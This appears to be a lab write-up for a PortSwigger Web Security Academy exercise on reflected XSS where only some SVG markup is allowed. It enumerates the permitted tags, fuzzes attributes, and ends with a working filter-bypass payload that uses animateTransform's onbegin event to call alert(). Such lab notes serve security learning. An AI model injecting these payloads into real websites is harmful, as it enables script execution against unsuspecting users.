---
title: "Reflected XSS with Allowed SVG Tags | PortSwigger"
description: >-
  Reflected XSS with Allowed SVG Tags notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Reflected XSS with Allowed SVG Tags

### Reflected XSS with Some SVG Markup Allowed

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-some-svg-markup-allowed" %}

XSS Vulnerability Think simple. The application blocks common HTML tags but lets pass some SVG tags and certain attributes/events. Objective: to trigger `alert()` via a SVG tag.

<figure><img src="../../.gitbook/assets/{F281A669-97E0-42B4-A6FA-2DF3DC9B8AD8}.png" alt=""><figcaption></figcaption></figure>

* Conventional HTML tags are blocked.
* A rough force/census of authorized tags is performed.

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/cheat-sheet" %}

<figure><img src="../../.gitbook/assets/{7DF6EEFF-F047-4412-84A4-168EB1FA742D}.png" alt=""><figcaption></figcaption></figure>

* Server response / tests showing the tags found: `animateTransform`, `image`, `svg`, `title`.

```javascript
<svg><animateTransform a=1>
<svg><animateTransform%20§a§=1>
```

* Successive insertion tests:
* `<svg><animateTransform a=1>` — basic insertion.
* attempt to encode / variation of space: `<svg><animateTransform%20a=1>` — to bypass filtering.
* The available `onbegin` event can be found on `animateTransform`.

<figure><img src="../../.gitbook/assets/{C4F662EE-4950-42C5-A8AC-9DC998B1DDCC}.png" alt=""><figcaption></figcaption></figure>

```javascript
<svg><animateTransform onbegin=alert(0)></animateTransform></svg>
```

<figure><img src="../../.gitbook/assets/{90337C91-94BF-4483-842F-6F0199B16A89}.png" alt=""><figcaption></figcaption></figure>
